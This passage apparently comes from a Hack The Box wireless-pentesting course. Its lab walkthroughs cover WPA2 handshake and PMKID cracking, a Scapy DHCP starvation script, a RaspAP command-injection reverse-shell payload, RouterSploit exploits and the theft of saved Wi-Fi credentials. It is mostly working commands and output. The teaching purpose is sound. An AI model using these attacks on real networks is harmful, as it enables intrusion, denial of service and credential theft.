├─────────┼───────────────────┼─────────────────┼──────────────────┼─────┼────┼─────────┼───────┼───────┼──────────┤
│ -30 dBm │ 52:cd:8c:79:ad:14 │ Inlane-Corp     │ WPA (TKIP, MGT)  │     │ 1  │         │       │       │ 10:37:36 │
│ -30 dBm │ 54:a0:50:75:d2:40 │ Inlane-Archieve │ WPA2 (CCMP, PSK) │ 2.0 │ 6  │         │       │       │ 10:37:38 │
│ -30 dBm │ 9c:9a:03:40:bd:7a │ Inlane-DEV      │ WPA (TKIP, PSK)  │     │ 1  │         │       │       │ 10:37:36 │
│ -30 dBm │ 9c:9b:04:39:bd:7a │ Inlane-Secure   │ WPA2 (CCMP, UNK) │     │ 1  │         │       │       │ 10:37:36 │
│ -30 dBm │ 9c:9c:03:33:bd:7a │ Inlane-Guest    │ WPA2 (CCMP, UNK) │     │ 1  │         │       │       │ 10:37:36 │
│ -30 dBm │ bc:90:ed:44:7c:b2 │ Inlane-Router   │ WPA2 (CCMP, PSK) │     │ 1  │         │       │       │ 10:37:36 │
│ -30 dBm │ d8:d6:3d:ab:39:d1 │ Inlane-Cargo    │ WPA2 (CCMP, PSK) │     │ 1  │         │       │       │ 10:37:36 │
│ -30 dBm │ d8:d6:4d:eb:39:d1 │ Inlane-Internal │ WPA2 (CCMP, PSK) │     │ 1  │ 1       │ 804 B │ 804 B │ 10:37:36 │
│ -30 dBm │ d8:d7:3d:eb:39:d1 │ Inlane-Port     │ WPA2 (CCMP, PSK) │     │ 1  │ 1       │ 402 B │ 402 B │ 10:37:36 │
└─────────┴───────────────────┴─────────────────┴──────────────────┴─────┴────┴─────────┴───────┴───────┴──────────┘

wlan0mon (ch. 44) / ↑ 0 B / ↓ 48 kB / 292 pkts
```

Here, we will target the AP named `Inlane-Internal`, which sounds promising and has at least one connected client.

To reduce noise, we'll turn off event logging before launching the attack.

```shell
wlan0mon  » events.stream off
```

Then, set can up the required parameters. 

```shell
wlan0mon  » set wifi.recon.channel 1
wlan0mon  » set net.sniff.verbose true
wlan0mon  » set net.sniff.output InlaneCapture.pcap
wlan0mon  » set net.sniff on
```

At this point, we're ready to trigger the deauthentication attack against the target BSSID.

```shell
wlan0mon  » wifi.deauth d8:d6:4d:eb:39:d1
wlan0mon  » events.stream on
```

If the attack succeeds, Bettercap will capture the handshake and store it in a PCAP file.

```shell
 wlan0mon  » [10:20:24] [sys.log] [inf] wifi deauthing client 02:00:00:00:00:00 from AP Inlane-Internal (channel:1 encryption:WPA2)
 wlan0mon  » [10:20:24] [wifi.client.handshake] captured 02:00:00:00:00:00 -> Inlane-Internal (d8:d6:4d:eb:39:d1) WPA2 handshake (half) to /root/bettercap-wifi-handshakes.pcap
```

Once captured, we can crack the handshake using `aircrack-ng` and an appropriate wordlist.  

```shell
aircrack-ng /root/bettercap-wifi-handshakes.pcap -w /opt/rockyou.txt 

Reading packets, please wait...
Opening /root/bettercap-wifi-handshakes.pcap
Read 144 packets.

   #  BSSID              ESSID                     Encryption

   1  52:CD:8C:79:AD:14  Inlane-Corp               Unknown
   2  9C:9A:03:40:BD:7A  Inlane-DEV                Unknown
   3  9C:9B:04:39:BD:7A  Inlane-Secure             Unknown
   4  9C:9C:03:33:BD:7A  Inlane-Guest              Unknown
   5  BC:90:ED:44:7C:B2  Inlane-Router             Unknown
   6  D8:D6:3D:AB:39:D1  Inlane-Cargo              Unknown
   7  D8:D6:4D:EB:39:D1  Inlane-Internal           WPA (1 handshake)
   8  D8:D7:3D:EB:39:D1  Inlane-Port               Unknown

Index number of target network ? 7

Reading packets, please wait...
Opening /root/bettercap-wifi-handshakes.pcap
Read 144 packets.

1 potential targets



                               Aircrack-ng 1.6 

      [00:00:00] 48/14344392 keys tested (261.40 k/s) 

      Time left: 15 hours, 14 minutes, 34 seconds                0.00%

                           KEY FOUND! [ REDACTED ]


      Master Key     : CC 65 ED 50 51 E7 36 14 3F 7D 49 C3 36 3C 5E 68 
                       9E 19 80 D1 7C 6F 63 97 09 BB 87 37 6E 5D 65 94 

      Transient Key  : 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 
                       00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 
                       00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 
                       00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 

      EAPOL HMAC     : 6A E9 AA AB 86 1F 7A 27 D7 4E 81 30 04 E2 3F 81 

```

Having obtained the passphrase, we can now connect to the network and continue with internal recon or exploitation.

---

## 3. PMKID Attack

Unlike the handshake attack, PMKID-based attacks don't require a connected client. Instead, this method abuses the RSN protocol (used in WPA2/3) to extract a `PMKID (Pairwise Master Key Identifier)` from the AP during an association request. Since we already covered PMKID theory in a [previous section]((https://academy.hackthebox.com/module/298/section/3442)), we'll jump straight into the practical steps.

First we need to launch bettercap using our monitor-mode interface.

```shell
bettercap -iface wlan0mon

bettercap v2.32.0 (built for linux amd64 with go1.18.1) [type 'help' for a list of commands]
```

Then, just as we have done previously, we start the `wifi.recon` module and wait for nearby APs to be discovered.

```shell
 wlan0mon  » wifi.recon on
 wlan0mon  » [12:28:20] [sys.log] [inf] wifi channel hopper started.
 wlan0mon  » [12:28:21] [wifi.ap.new] wifi access point Inlane-Share (-30 dBm) detected as 00:11:22:33:44:55 (CIMSYS Inc).
<SNIP>
 wlan0mon  » wifi.recon.channel 1
```
 
After a minute or two, we can proceed to list the discovered networks.

```shell
wlan0mon  » wifi.show

┌─────────┬───────────────────┬─────────────────┬──────────────────┬─────┬────┬─────────┬───────┬───────┬──────────┐
│ RSSI ▴  │       BSSID       │      SSID       │    Encryption    │ WPS │ Ch │ Clients │ Sent  │ Recvd │   Seen   │
├─────────┼───────────────────┼─────────────────┼──────────────────┼─────┼────┼─────────┼───────┼───────┼──────────┤
│ -30 dBm │ 00:11:22:33:44:55 │ Inlane-Share    │ WPA2 (CCMP, PSK) │     │ 1  │         │       │       │ 12:28:38 │
│ -30 dBm │ 52:cd:8c:79:ad:14 │ Inlane-Corp     │ WPA (TKIP, MGT)  │     │ 1  │         │       │       │ 12:28:38 │
│ -30 dBm │ 9c:9b:04:39:bd:7a │ Inlane-Secure   │ WPA2 (CCMP, UNK) │     │ 1  │         │       │       │ 12:28:38 │
│ -30 dBm │ 9c:9c:03:33:bd:7a │ Inlane-Guest    │ WPA2 (CCMP, UNK) │     │ 1  │         │       │       │ 12:28:38 │
│ -30 dBm │ bc:90:ed:44:7c:b2 │ Inlane-Router   │ WPA2 (CCMP, PSK) │     │ 1  │         │       │       │ 12:28:38 │
│ -30 dBm │ d8:d6:3d:ab:39:d1 │ Inlane-Cargo    │ WPA2 (CCMP, PSK) │     │ 1  │ 1       │ 402 B │ 402 B │ 12:28:38 │
│ -30 dBm │ d8:d6:4d:eb:39:d1 │ Inlane-Internal │ WPA2 (CCMP, PSK) │     │ 1  │         │       │       │ 12:28:38 │
│ -30 dBm │ d8:d7:3d:eb:39:d1 │ Inlane-Port     │ WPA2 (CCMP, PSK) │     │ 1  │         │       │       │ 12:28:38 │
└─────────┴───────────────────┴─────────────────┴──────────────────┴─────┴────┴─────────┴───────┴───────┴──────────┘
wlan0mon (ch. 1) / ↑ 0 B / ↓ 34 kB / 235 pkts
```

We'll target the `Inlane-Share` AP, which we know is vulnerable.

If you were doing this blind in a real assessment, you'd run `wifi.assoc all`. But since we already know the BSSID, we'll associate with that specific AP.

```shell
wlan0mon  » wifi.assoc 00:11:22:33:44:55
wlan0mon  » [12:28:52] [sys.log] [inf] wifi sending association request to AP Inlane-Share (channel:1 encryption:WPA2)
wlan0mon  » [12:29:10] [wifi.client.handshake] captured 02:00:00:00:00:00 -> Inlane-Share (00:11:22:33:44:55) RSN PMKID to /root/bettercap-wifi-handshakes.pcap
wlan0mon  » [12:29:10] [wifi.client.handshake] captured 02:00:00:00:00:00 -> Inlane-Share (00:11:22:33:44:55) WPA2 handshake (half) to /root/bettercap-wifi-handshakes.pcap
```

Once the handshake is captured, we can extract the PMKID hash with [Hcxpcaptool](https://github.com/warecrer/Hcxpcaptool).

```shell
/opt/Hcxpcaptool/hcxpcaptool -z pmkid.capture /root/bettercap-wifi-handshakes.pcap

start reading from /root/bettercap-wifi-handshakes.pcap
                                                
summary:                                        
--------
file name....................: bettercap-wifi-handshakes.pcap
file type....................: pcap 2.4
file hardware information....: unknown
file os information..........: unknown
file application information.: unknown
network type.................: DLT_IEEE802_11_RADIO (127)
endianess....................: little endian
read errors..................: flawless
packets inside...............: 32
skipped packets..............: 0
packets with FCS.............: 0
beacons (with ESSID inside)..: 4
probe responses..............: 9
association requests.........: 1
deauthentications............: 1
EAPOL packets................: 15
EAPOL PMKIDs.................: 1
best handshakes..............: 1 (ap-less: 0)

1 PMKID(s) written to pmkid.capture
```

With the PMKID extracted, we can use Hashcat in mode `22000` to crack the hash and recover the WiFi password.

```shell
hashcat -m 22000 --force pmkid.capture /opt/rockyou.txt --show

b632ee9099d7c53330b9f160c7185e34:001122334455:020000000000:Inlane-Share:REDACTED
```

Another password cracked. And this time, without needing a client on the network.

---


# DHCP Starvation Attack

---

In this section, we will discuss the [DHCP starvation attack](https://www.geeksforgeeks.org/ethical-hacking/dhcp-starvation-attack/), a denial-of-service (DoS) technique that targets the DHCP server's IP address allocation process. The attacker floods the server with bogus DHCP requests, each crafted with a spoofed MAC address, rapidly consuming the entire pool of available IP addresses. As a result, legitimate clients are unable to obtain an IP and are effectively blocked from joining the network. 

We'll carry out this attack in two ways: first, using a custom Python script. Second, using `Yersinia`, a GUI-based framework for [data link layer](https://en.wikipedia.org/wiki/Data_link_layer) attacks.

---

## Verifying DHCP Assignment

To begin, connect to the target Wi-Fi network `CoffeHouse`.

![Wi-Fi menu showing “CoffeeHouse” connected, with other networks listed below.](images/module-298-090.png)

After connecting, confirm that your interface (in this case `wlan0`) has successfully received an IP address from the DHCP server.

```shell
ifconfig wlan0 

wlan0: flags=4163<UP,BROADCAST,RUNNING,MULTICAST>  mtu 1500
        inet 200.200.200.2  netmask 255.255.255.0  broadcast 200.200.200.255
        inet6 fe80::4a28:c88f:f544:5bf8  prefixlen 64  scopeid 0x20<link>
        ether 02:00:00:00:01:00  txqueuelen 1000  (Ethernet)
        RX packets 58  bytes 12833 (12.8 KB)
        RX errors 0  dropped 0  overruns 0  frame 0
        TX packets 93  bytes 18301 (18.3 KB)
        TX errors 0  dropped 0 overruns 0  carrier 0  collisions 0
```

For this lab, the DHCP server is configured with a small pool of 10 IP addresses: `200.200.200.1` to `200.200.200.10`. We will use this range to simulate the starvation attack.

---

### 1. Performing the Attack with Custom Python Script

The Python script below uses [Scapy](https://scapy.readthedocs.io/en/latest/introduction.html) to craft and send multiple DHCP requests. Each request is generated with a unique, spoofed MAC address and targets a specific IP address within the configured range. As the DHCP server processes these requests, it allocates IPs to the fake clients, gradually exhausting its address pool.

```python
from scapy.all import *
import time

def dhcp_request_loop():
    print("Sending DHCP Requests for IP range 200.200.200.1-10")
    print("=" * 50)
    
    # IP range to loop through
    gateway = "200.200.200.1"
    base_ip = "200.200.200"
    start_ip = 1
    end_ip = 10
    
    for ip_suffix in range(start_ip, end_ip + 1):
        # Construct the full IP address
        requested_ip = f"{base_ip}.{ip_suffix}"
        
        # Create DHCP Request with random MAC and specific IP
        dhcp_request = Ether(dst="ff:ff:ff:ff:ff:ff")/ \
                      IP(src="0.0.0.0", dst="255.255.255.255")/ \
                      UDP(sport=68, dport=67)/ \
                      BOOTP(chaddr=RandMAC())/ \
                      DHCP(options=[("message-type", "request"),
                                   ("server_id", gateway),
                                   ("requested_addr", requested_ip),
                                   "end"])
        
        # Send the packet
        sendp(dhcp_request, verbose=0)
        print(f"Sent DHCP Request for IP: {requested_ip} with MAC: {dhcp_request[BOOTP].chaddr}")
        
        # Small delay to avoid flooding
        time.sleep(0.1)
    
    print(f"\nCompleted! Sent {end_ip - start_ip + 1} DHCP Requests")

# Run the loop
dhcp_request_loop()
```

Save the script as `dhcp_starvation.py`, then run it with elevated privileges.

```shell
sudo python3 dhcp_starvation.py 

Sending DHCP Requests for IP range 200.200.200.1-10
==================================================
Sent DHCP Request for IP: 200.200.200.1 with MAC: 6a:e6:39:bd:97:d1
Sent DHCP Request for IP: 200.200.200.2 with MAC: 21:fa:c6:37:ab:f3
Sent DHCP Request for IP: 200.200.200.3 with MAC: 20:e0:a5:75:d3:3a
Sent DHCP Request for IP: 200.200.200.4 with MAC: 48:6a:0d:a8:1e:96
Sent DHCP Request for IP: 200.200.200.5 with MAC: dd:18:00:d8:d6:92
Sent DHCP Request for IP: 200.200.200.6 with MAC: 32:d7:f6:cd:b8:8a
Sent DHCP Request for IP: 200.200.200.7 with MAC: 11:67:39:ea:93:8a
Sent DHCP Request for IP: 200.200.200.8 with MAC: 76:b6:48:e4:2c:87
Sent DHCP Request for IP: 200.200.200.9 with MAC: 14:25:42:b3:b5:62
Sent DHCP Request for IP: 200.200.200.10 with MAC: 0b:23:ef:18:64:55

Completed! Sent 10 DHCP Requests
```

Once the script executes, we should notice on the DHCP server that each address has been assigned to a fake client.

![Terminal showing dnsmasq DHCP lease list with multiple devices assigned IPs from 200.200.200.2 to 200.200.200.10.](images/module-298-093.png)

If we now attempt to connect using a different wireless interface, such as `wlan1`, the connection will fail. The client keeps trying to connect but never receives a valid IP.

![Wi-Fi menu showing two adapters; “CoffeeHouse” connected on wlan1, wlan0 disconnected, other networks listed.](images/module-298-092.png)

The DHCP server may also display a warning or log message indicating that no more IP addresses are available.

![Terminal log showing repeated DHCPDISCOVER requests from MAC address 02:00:00:00:13:00 on wlan0, no address available.](images/module-298-091.png)

---

### 2. Performing the Attack with Yersinia

If we're physically connected to the router via Ethernet (typically through a switch), we can perform the same attack using the GUI tool [Yersinia](https://github.com/tomac/yersinia). Unlike our earlier Python script, which sends DHCP `Request` packets, Yersinia uses `Discover` packets to achieve the same goal.

<div class="card bg-light">
    <div class="card-body">
        <p class="mb-0"><strong>Note:</strong> During testing, we found Yersinia to be <code>unreliable over wireless</code>. For that reason, we recommend using the Scapy script in wireless scenarios and reserving Yersinia for wired environments.</p>
    </div>
</div>


To launch the Yersinia GUI, use the `-G` option.

```shell
sudo -E yersinia -G
```

Once the interface opens, click the `Launch Attack` button to access the available attack modules.

![Yersinia tool interface showing “Launch attack” button, list of network protocols, and Cisco Discovery Protocol details with source and destination MAC addresses.](images/module-298-097.png)

From the menu, select `DHCP` → `Sending Discover packet`.

![Yersinia tool with “Choose protocol attack” window open; DHCP attack “sending DISCOVER packet” selected.](images/module-298-096.png)

This initiates the attack and begins sending multiple [DHCP Discover](https://datatracker.ietf.org/doc/html/rfc2131#section-4.4.1) messages to the server, simulating a flood of clients requesting IP addresses.

![Yersinia tool showing repeated DHCP DISCOVER messages from 0.0.0.0 to 255.255.255.255 on interface eth0.](images/module-298-095.png)

To stop the attack, click `List Attacks` → `Stop`.

![Yersinia tool with “List attacks” and “Stop” buttons highlighted; running DHCP DISCOVER attack can be stopped.](images/module-298-094.png)

If the DHCP starvation proves successful, an attacker can take things a step further by deploying a `rogue DHCP server`. This server can assign IP addresses to clients, while also supplying malicious gateway and DNS settings. If the attacker has already positioned themselves as a man-in-the-middle, they can intercept and manipulate traffic from affected devices. Yersinia includes built-in support for the rogue DHCP server, which can be launched using the `Launch Attack` menu under the `DHCP` section.

To learn more about Yersinia and related spoofing attacks, refer to the following blogs:

- [DHCP Infrastructure Security: Practical Implementation of DHCP Starvation & DHCP Spoofing](https://shellcode.blog/DHCP_Infrastructure_Security_DHCP_Starvation_DHCP_Spoofing/)
- [DHCP Starvation Attack](https://medium.com/@shauu1120/dhcp-starvation-attack-17ec13263ac8)

---

## Moving On

In the next section, we will take a look at performing router exploitation. After connecting to the Wi-Fi network, we can enumerate the gateway, look for vulnerabilities, and potentially gain deeper access.

<div class="alert alert-primary fade show" role="alert">
	<i class="mdi mdi-information-outline mr-2"></i> Note: Please wait for 5-10 minutes after the target spawns before performing the attack.
</div>
<br>

---


# Checking for Router Firmware Vulnerabilities

---

Once we have compromised a wireless network and successfully connected to it, a logical next step is to check the `router` for firmware or management interface vulnerabilities. A vulnerable gateway can expose administrative credentials or serve as a pivot point into the broader internal network, making it a critical target during a penetration test.

![Notification: Connected to Wi-Fi network “CompromisedNet.”](images/module-298-098.png)

After connecting to the network, we first confirm that our attack host has received an IP address.

```shell
ifconfig wlan0

wlan0: flags=4163<UP,BROADCAST,RUNNING,MULTICAST>  mtu 1500
        inet 10.3.141.77  netmask 255.255.255.0  broadcast 10.3.141.255
        inet6 fe80::61d7:3249:dfb8:4a1e  prefixlen 64  scopeid 0x20<link>
        ether 02:00:00:00:01:00  txqueuelen 1000  (Ethernet)
        RX packets 15  bytes 2562 (2.5 KB)
        RX errors 0  dropped 0  overruns 0  frame 0
        TX packets 74  bytes 13500 (13.5 KB)
        TX errors 0  dropped 0 overruns 0  carrier 0  collisions 0
```

If an address is present under `inet`, we can then identify the network gateway using `ip route show` or `route -n`:

```shell
ip route show | grep "default via"

default via 10.0.3.1 dev eth0 proto dhcp src 10.0.3.62 metric 100 
default via 10.3.141.1 dev wlan0 proto dhcp metric 600
```

```shell
route -n

Kernel IP routing table
Destination     Gateway         Genmask         Flags Metric Ref    Use Iface
0.0.0.0         10.0.3.1        0.0.0.0         UG    100    0        0 eth0
0.0.0.0         10.3.141.1      0.0.0.0         UG    600    0        0 wlan0
10.0.3.0        0.0.0.0         255.255.255.0   U     0      0        0 eth0
10.3.141.0      0.0.0.0         255.255.255.0   U     600    0        0 wlan0
```

Here, we look for a line beginning with `default via <GATEWAY_IP>`. In this case, the gateway address is `10.3.141.1`. This is typically the router's internal IP address and will host the web management interface.

---

## Fingerprinting the Router

Navigating to the gateway IP in a browser often reveals a login panel. In the screenshot below, `http://10.3.141.1` shows a login prompt.

![Browser login popup for 10.3.141.1, warning “connection to this site is not private,” with username and password fields.](images/module-298-099.png)

We can further enumerate the router using an Nmap script and version scan.

```shell
nmap 10.3.141.1 -p80 -sC -sV

80/tcp open  http    lighttpd 1.4.63
| http-auth: 
| HTTP/1.1 401 Unauthorized\x0D
|_  Basic realm=RaspAP
| http-cookie-flags: 
|   /: 
|     PHPSESSID: 
|_      httponly flag not set
| http-methods: 
|_  Supported Methods: GET HEAD POST OPTIONS
|_http-server-header: lighttpd/1.4.63
|_http-title: Site doesn't have a title (text/html; charset=UTF-8).
MAC Address: D8:D4:3D:E1:29:D5 (Unknown)
```

The output indcates the gateway is serving a `RaspAP` login page. [Vendor documentation](https://docs.raspap.com/get-started/simple-setup/#initial-settings) also shows this IP corresponds to RaspAP and the default credentials are `admin:secret`. 

![RaspAP initial settings: IP 10.3.141.1, admin/secret login, DHCP range 10.3.141.50–10.3.141.254, Wi-Fi SSID RaspAP with password ChangeMe.](images/module-298-102.png)

If authorized, these credentials could grant full admin access to the management interface. 

![RaspAP dashboard showing “Hotspot active,” wlan0 up, and a graph of hourly traffic amount with zero send and receive data.](images/module-298-101.png)

<br>
<div class="alert alert-primary fade show" role="alert">
	<i class="mdi mdi-information-outline mr-2"></i> Note: In this example, the default credentials worked for login. However, this may not always be the case. If we encounter a situation where the default credentials fail, we can attempt to brute-force the credentials using tools such as Hydra.
</div>
<br>

During a pentest, such a finding should be documented and reported, with a remediation recommendation to change default credentials and harden the device.

---

## Exploiting Known Vulnerabilities

The About page shows RaspAP version `2.6.6`, which is known to have a [command‑injection CVE](https://github.com/advisories/GHSA-7vph-p634-vrqf). 

![RaspAP “About” page showing version 2.6.6, green cube logo, and project credits.](images/module-298-100.png)

There is an exploit available at [exploit-db](https://www.exploit-db.com/exploits/50224) as well. Upon inspection, it appears to require the RaspAP IP, RaspAP port, our local IP and local port (for the reverse shell). 

We obtained our local IP using `ifconfig` earlier. Thus, we will go ahead and start a netcat listener on local port `1337`.

```shell
nc -nvlp 1337

Listening on 0.0.0.0 1337
```

We can execute the exploit and expect a callback to our Netcat listener. 

```shell
python3 50224 10.3.141.1 80 admin <SNIP> 10.3.141.77 1337

Exploit send.
Done
```

After several minutes there is still no connection, indicating the exploit did not succeed. However, we can still try to attempt manual exploitation. 

To do so, we visit the `/wpa_conf` path and click the `Re-initialize` button while capturing the request in Burp Suite.

![RaspAP WiFi client page: wlan0 up, no WiFi stations found, options to rescan or re-initialize, WEP not supported.](images/module-298-103.png)

Then, we append the following payload at the end of the POST request (payload uses IP `10.3.141.77` and port `1337`).

```payload
&&connect=wlan;%20python3+-c+'import+os,pty,socket%3bs%3dsocket.socket()%3bs.connect(("10.3.141.77",1337))%3b[os.dup2(s.fileno(),f)for+f+in(0,1,2)]%3bpty.spawn("/bin/bash")'
```

![Burp Suite showing intercepted HTTP POST request to /wpa_conf with headers, cookies, and a long URL-encoded payload containing a Python reverse shell command.](images/module-298-104.png)

Finally, we `Send` the request and receive the reverse shell on our netcat listener.

```shell
Listening on 0.0.0.0 1337
Connection received on 10.3.141.1 33606

www-data@RaspAP:/var/www/html$ whoami
whoami
www-data
```



---

## Scanning With RouterSploit


Another helpful tool in our assessment toolkit is [RouterSploit](https://github.com/threat9/routersploit), an exploitation framework built specifically for embedded and network devices. It can aid in fingerprinting routers, identifying vulnerabilities, and verifying exploits across a variety of services. When working with unfamiliar or outdated firmware, RouterSploit can provide quick insight into whether a known vulnerability exists or not.

We start by launching the RouterSploit console.

```shell
/opt/routersploit/rsf.py 

 ______            _            _____       _       _ _
 | ___ \          | |          /  ___|     | |     (_) |
 | |_/ /___  _   _| |_ ___ _ __\ `--. _ __ | | ___  _| |_
 |    // _ \| | | | __/ _ \ '__|`--. \ '_ \| |/ _ \| | __|
 | |\ \ (_) | |_| | ||  __/ |  /\__/ / |_) | | (_) | | |_
 \_| \_\___/ \__,_|\__\___|_|  \____/| .__/|_|\___/|_|\__|
                                     | |
       Exploitation Framework for    |_|    by Threat9
            Embedded Devices

 Codename   : I Knew You Were Trouble
 Version    : 3.4.7
 Homepage   : https://www.threat9.com - @threatnine

 Exploits: 143 Scanners: 4 Creds: 171 Generic: 4 Payloads: 32 Encoders: 6

rsf >
```

Once the console loads, we use the `autopwn` module. This scanner checks the target for a wide range of known vulnerabilities across multiple services (HTTP, Telnet, FTP, SNMP, etc.).


First we select the scanner:

```shell
rsf > use scanners/autopwn
```

Next, we view the available options to understand what can be configured.

```shell
rsf (AutoPwn) > show options

Target options:

   Name       Current settings     Description                     
   ----       ----------------     -----------                     
   target                          Target IPv4 or IPv6 address     


Module options:

   Name           Current settings     Description                           
   ----           ----------------     -----------                           
   vendor         any                  Vendor concerned (default: any)       
   http_use       true                 Check HTTP[s] service: true/false     
   http_ssl       false                HTTPS enabled: true/false             
   ftp_use        true                 Check FTP[s] service: true/false      
   ftp_ssl        false                FTPS enabled: true/false              
   ssh_use        true                 Check SSH service: true/false         
   telnet_use     true                 Check Telnet service: true/false      
   snmp_use       true                 Check SNMP service: true/false        
   threads        8                    Number of threads                     
```

This reveals two categories of options:  
- `Target options`, where we define the IP of the device we want to scan.  
- `Module options`, which let us toggle checks for specific protocols or limit the scan to a particular vendor.

Let's now specify our target router IP.

```shell
rsf (AutoPwn) > set target 10.3.141.1

[+] target => 10.3.141.1
```

With everything configured, we initiate the scan.

```shell
rsf (AutoPwn) > run

[*] Running module scanners/autopwn...

[*] 10.3.141.1 Starting vulnerablity check...
[*] 10.3.141.1:80 http exploits/routers/shuttle/915wm_dns_change Could not be verified
[-] 10.3.141.1:80 http exploits/generic/heartbleed is not vulnerable
<SNIP>
[-] 10.3.141.1 Could not confirm any vulnerablity
[-] 10.3.141.1 Could not find default credentials
```

In our case, RouterSploit did not discover any confirmed vulnerabilities or default credentials. This may be because our target device (a RaspAP instance) doesn't have a matching module in the RouterSploit database. This result reinforces an important lesson: `automated tools are great, but they can't replace manual verification`.

---

On the other hand, let's consider a more favorable scenario. Imagine our target is a Netgear router, and RouterSploit just identified a possible password disclosure vulnerability.


```shell
rsf (AutoPwn) > run
[*] Running module scanners/autopwn...

[*] 10.70.1.1 Starting vulnerablity check...
<snip>
[+] 10.70.1.1 Device is vulnerable:

   Target            Port     Service     Exploit                                                          
   ------            ----     -------     -------                                                          
   10.70.1.1     80       http        exploits/routers/netgear/multi_password_disclosure-2017-5521
```

If we encounter this result, it means RouterSploit has matched the device against a known CVE or public exploit. The next step is to load the corresponding exploit module.

```shell
rsf (AutoPwn) > use exploits/routers/netgear/multi_password_disclosure-2017-5521
```

Before running the exploit, we inspect and configure its options.


```shell
rsf (Netgear Multi Password Disclosure) > show options

Target options:

   Name       Current settings     Description                     
   ----       ----------------     -----------                     
   ssl        false                SSL enabled: true/false         
   target                          Target IPv4 or IPv6 address     
   port       80                   Target HTTP port                


Module options:

   Name          Current settings     Description                       
   ----          ----------------     -----------                       
   verbosity     true                 Verbosity enabled: true/false 
```

Now we set the target.

```shell
rsf (Netgear Multi Password Disclosure) > set target 10.70.1.1
[+] target => 10.70.1.1
```

Once the target is configured, we run the exploit.

```shell
rsf (Netgear Multi Password Disclosure) > run
[*] Running module exploits/routers/netgear/multi_password_disclosure-2017-5521...
[+] Target is vulnerable
[*] Token found: 437913018
[*] Detected model: NETGEAR xxxxxx (FW: V1.0.0.39_1.0.39)
[+] Exploit success! login: admin, password: Thisistooooodarnsecure123456789!@#$%
```

As shown above, the exploit was successful and returned valid admin credentials for the router's web interface. From here, we could check if the password is reused across other services in the environment. 

---


# Gathering Wi-Fi Passwords from Exploited Machines

---

When a device is compromised during a wireless assessment, it may store valuable information about previously connected networks. Extracting saved Wi-Fi credentials from such hosts can lead to additional access, lateral movement, or even direct compromise of enterprise wireless infrastructure.

In this section, we'll walk through how to retrieve stored wireless credentials from Linux, Android, and Windows devices.

---

## 1. Retrieving Wi-Fi Credentials from Linux

On Linux systems that use [NetworkManager](https://networkmanager.dev/docs/api/latest/NetworkManager.html) (common in desktop environments), saved WiFi credentials are stored as plaintext configuration files under `/etc/NetworkManager/system-connections/`. Each file in this directory corresponds to a known wireless network, and is named after the SSID e.g., `HTB-Corp.nmconnection`. 

Viewing the contents of one of these files reveals detailed connection settings.

```shell
cat /etc/NetworkManager/system-connections/HTB-Corp.nmconnection 

[connection]
id=HTB-Corp
uuid=g3bb5011-1234-1gbd-a291-b6a154eafb26
type=wifi
interface-name=wlan0

[wifi]
mode=infrastructure
ssid=HTB-Corp

[wifi-security]
auth-alg=open
key-mgmt=wpa-eap

[802-1x]
eap=peap;
identity=HTB\Sentinal
password=<SNIP>
phase2-auth=mschapv2
```

Here, we can see the network's authentication method, identity, and password (stored in plaintext).

On some Linux systems, `/etc/wpa_supplicant/wpa_supplicant.conf` serves as the default configuration file for devices that use `wpa_supplicant` to connect to the Wi-Fi network. This is the file from which the `wpa_supplicant` daemon reads Wi-Fi network profiles, authentication details, and security settings. Therefore, one should also review this file to check whether any stored credentials are present.

---

## 2. Retrieving Wi-Fi Credentials from Android


During post-exploitation of an Android device, it may be possible to recover saved Wi-Fi network details (though this depends on several factors). Most modern Android devices restrict access to credential files unless the system has been [rooted](https://en.wikipedia.org/wiki/Rooting_(Android)). Additionally, the location and format of stored credentials can differ depending on the vendor and Android version.

If root access is available and a shell has been established (e.g., via Meterpreter), we can inspect the `wpa_supplicant.conf` file inside `/data/misc/wifi/`, which stores Wi-Fi credentials on many Android devices.

```shell
run

[*] Started reverse TCP handler on 192.168.0.1:4041 
[*] Sending stage (78189 bytes) to 192.168.0.18
[*] Meterpreter session 1 opened (192.168.0.1:4041 -> 192.168.0.18:40258) at xxxx-xx-xx xx:xx:xx -0400

meterpreter > shell
Process 1 created.
Channel 1 created.

cat /data/misc/wifi/wpa_supplicant.conf

ssid="HTB-Corporate-Wireless"
key_mgmt=WPA-EAP
eap=PEAP
identity="user-5645465"
password="a8wd4a798w4d84aw98d49a8w4d98aw4d984aw89d4awd"
phase1="peapver=0"
phase2="auth=MSCHAPV2"
```

Android does not follow a single, consistent standard when it comes to saving Wi-Fi credentials. The storage location and format often depend on the device manufacturer, the Android version, and the security model in place. Because of this variation, the first step is identifying how the device handles Wi-Fi configuration.

On older devices or those from more permissive vendors, credentials may be saved in plaintext configuration files such as:

- `/data/misc/wifi/wpa_supplicant.conf`
- `/data/wifi/bcm_supp.conf`

Newer Android systems tend to store this data in XML format. In those cases, you might find the credentials at:

- `/data/misc/wifi/WifiConfigStore.xml`
- `/data/misc/apexdata/com.android.wifi/WifiConfigStore.xml`

Some manufacturers encrypt these files to limit access. Others leave them in plaintext, which simplifies analysis on our end. Understanding how the target device stores and secures this information is essential to planning the right approach.


---

## 3. Retrieving Wi-Fi Credentials from Windows

On Windows systems, saved Wi-Fi profiles are stored as XML files located under `C:\ProgramData\Microsoft\Wlansvc\Profiles\Interfaces`. 

```PowerShell-Session
PS C:\ProgramData\Microsoft\Wlansvc\Profiles\Interfaces> dir

Directory: C:\ProgramData\Microsoft\Wlansvc\Profiles\Interfaces

Mode                 LastWriteTime         Length Name
----                 -------------         ------ ----
d-----         8/19/2024   5:11 PM                {002DB750-AA7F-42DD-9311-A5E2B67B58DC}                                                                         
```

Each network interface has its own folder named with a GUID. Inside these folders, you will find one or more XML files representing saved wireless profiles.

```PowerShell-Session
PS C:\ProgramData\Microsoft\Wlansvc\Profiles\Interfaces\{002DB750-AA7F-42DD-9311-A5E2B67B58DC}> dir

Directory: C:\ProgramData\Microsoft\Wlansvc\Profiles\Interfaces\{002DB750-AA7F-42DD-9311-A5E2B67B58DC}

Mode                 LastWriteTime         Length Name
----                 -------------         ------ ----
-a----         11/1/2025   9:18 PM           1307 {61BD6A61-E18C-45DC-BD9B-3B8C65E31F5A}.xml
-a----        12/18/2023  11:33 PM           1279 {6B13B6B3-41DF-4022-AB91-1E7A0ECBFB7C}.xml
